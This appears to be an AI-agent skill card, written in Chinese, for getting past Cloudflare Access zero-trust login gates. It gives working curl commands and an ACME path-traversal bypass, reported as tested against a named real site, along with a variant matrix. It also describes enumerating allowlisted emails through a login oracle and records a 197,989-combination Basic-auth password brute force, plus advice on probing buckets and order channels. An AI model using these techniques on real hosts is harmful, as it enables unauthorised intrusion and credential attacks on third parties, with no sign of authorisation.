---
name: cloudflare-access-gate-bypass
aliases: ["跳转到CF登录页了", "CFAccess门怎么过", "302到那个单点登录", "零信任网关挡前面了"]
description: "Use when a host 302s to <team>.cloudflareaccess.com."
version: 1.0.0
tags: [cloudflare, access, zero-trust, tunnel, waf-bypass, recon, pentest]
---

# Cloudflare Access (Zero Trust) 应用门：识别、穿越、分诊

目标全子域 302 到同一个 `<team>.cloudflareaccess.com` 时，别再按 WAF 打。Access 是**服务端策略门**：没有 `Just a moment`、没有 `cf_clearance` 可复用、CDP 复用会话无效；后面常是 `cloudflared` Tunnel → **公网无源站，源站溯源 50 法全部白费**。本卡只管这一层。

配套（用户自有卡，不重叠）：`cloudflare-bypass` 管 WAF/429/质询/源站；`cdn-waf-admin-gate-triage` 管 CDN 分层后台闸门。

## 1. 判定（30 秒）

```bash
curl -sI https://host/ | grep -i '^location:'            # 302 → <team>.cloudflareaccess.com/cdn-cgi/access/login/...
curl -s  https://host/.well-known/cloudflare-access-protected-resource/ | head -c 400   # team/aud 元数据
curl -sI https://host/cdn-cgi/access/get-identity        # 401/403 JSON
```

- 登录页标题常为 `Log in to <app-name>`，app-name 直接告诉你后台叫什么。
- team 根是 `Access: App Launcher`，JS 里只有 passkey 端点——拿不到策略。
- **所有子域（admin/api/内部面板）都跳同一个 team = 一条门守全线，穿一次全开。**

## 2. 绕过：ACME 路径穿越（实测唯一有效）

```bash
curl -s -o /dev/null -w "%{http_code} %{size_download}\n" \
  "https://admin.target/.well-known/acme-challenge/..%2f..%2f"
```

原理：Access 的路径匹配看**原始 URI**，`..%2f..%2f` 不落在任何 app 路由里 → 放行到源站；源站 nginx 解码后归一化，实际落到 `/` → 返回应用根，**Access 整层被跳过**。

实测（amao.pro「大喜号铺」，2026-11，team `tight-frog-3718`）：

| 请求 | 结果 |
|---|---|
| `GET /` | 302 → `cloudflareaccess.com/cdn-cgi/access/login/...` |
| 穿越 on `admin.` | **401 `WWW-Authenticate: Basic realm="Daxi Operations"`**（Access 跳了，落到源站 nginx Basic） |
| 穿越 on `kelon.` | **200，12,539 bytes 运营后台 SPA**（标题 `大喜功夫胖号铺运营后台`） |

`..%2f..%2f<path>` 可摸源站任意路径（例如 `/..%2f..%2frobots.txt`）。

## 3. 变体矩阵（别重跑）

| 变体 | 结果 |
|---|---|
| `..%2f..%2f` 单层 | ✅ 绕过 |
| `..%2f..%2f..%2f` 三级 | ❌ CF 400 |
| `%2e%2e/%2e%2e/`、`..%252f..%252f`、`..%5c..%5c` | ❌ 仍 302 |
| `//`、`/%2e/`、`;`、方法矩阵（OPTIONS/PUT/DELETE/PATCH） | ❌ 全 302 / nginx 501 |
| SNI/Host 分离、absolute-URI、`--resolve` 换 Host | ❌ 仍 302 |
| 伪 `CF-Connecting-IP` | ❌ 边缘 403 |
| favicon/robots/manifest/sw.js/assets | ❌ 200 但 body 是 Access 登录页 |
| 临时邮箱 / mail-tester OTP | ❌ 零投递（非 allow-all） |

**限制**：只有 nginx 归一化到 `/` 的请求有效——是「进首页」，不是任意文件读取；`.env`/`.git/config`/`.htpasswd` 仍 404/401。**只认单层 `..%2f..%2f`，到这就收。**

## 4. 策略 oracle（决定值不值得打邮箱）

| 输入 | 响应 | 含义 |
|---|---|---|
| 白名单邮箱 + 错码 | `Invalid code` / 照常发码 | 在策略内 |
| 非白名单邮箱 | `That account does not have access.` | 不在策略内 |

可无成本批量枚举 `admin@/daxi@/boss@/amao@/...` 筛白名单邮箱（实测全部 NOT_ALLOWED = 具体邮箱白名单，非域级）。一次性邮箱零投递直接判死，别耗轮次。

## 5. 命中之后分诊

- **401 Basic**：`WWW-Authenticate` 的 realm 就是后台名。只测 10–20 个默认/品牌口令，不中即判死——实测 197,989 组合（rockyou 5k–50k × 6 用户 + 品牌口令 + 中文定向）**0 中**。
- **200 SPA**：穿越只能取根页面；`_next/static/*` chunk、深层路由（`/login` `/dashboard` `/orders` `/api/*`）全部 404 或回 Access。下一步是找真实入口（子域/旁站/数据面），不是继续穿越。
- **两条路都封死时**：转公开数据面（文档站/OpenAPI/公开群/订单流），别在 Basic 字典上烧小时。

## 6. Pitfalls

- **Access 的 302 不是质询页。** 开 CDP 等 8–12 秒、找 `cf_clearance` 全是白跑；Access 在边缘就拒绝，根本没下发挑战。
- **Access 后的站几乎一定有 Tunnel。** 证书透明只出 5 个名字、全指 CF、无 MX/无历史 DNS = 无源站，停掉溯源，把预算投到应用层。
- **HMAC 四头 API 的 key oracle 是陷阱。** `缺头→nonce→key 格式→sign 格式→查库→验签` 能判 key 是否存在，但 secret 只在创建时展示一次；9.9 万数字 key + 2,741 字典候选实测 0 收益。去后台/JS bundle/文档找 secret。
- **匿名下载口基本不存在。** `/orders/{id}/files/0`、`/f/1`、`/dl/1`、`/download?orderId=` 一律 401/404；交付物在后台库存模块。
- **云桶撞名。** 常见词桶名在阿里云四区域都存在但 403 私有，或 200 但是别家 IoT 图床——按内容验证归属再算战果。
- **TG 订单群只是流水。** `t.me/<group>/<id>?embed=1` 匿名可读订单通知，但只有打码用户 ID/商品/单价，无号码/session/tdata；真实账号要后台库存接口。

## 7. 关联

- 证据与完整变体记录：`references/acme-traversal-evidence.md`
- WAF/429/质询/源站：`cloudflare-bypass`、`cdn-origin-tracing`
- CDN 分层后台闸门：`cdn-waf-admin-gate-triage`
- 出口被封/换 IP：`ip-ban-bypass`、`egress-rotation-and-ban-hygiene`
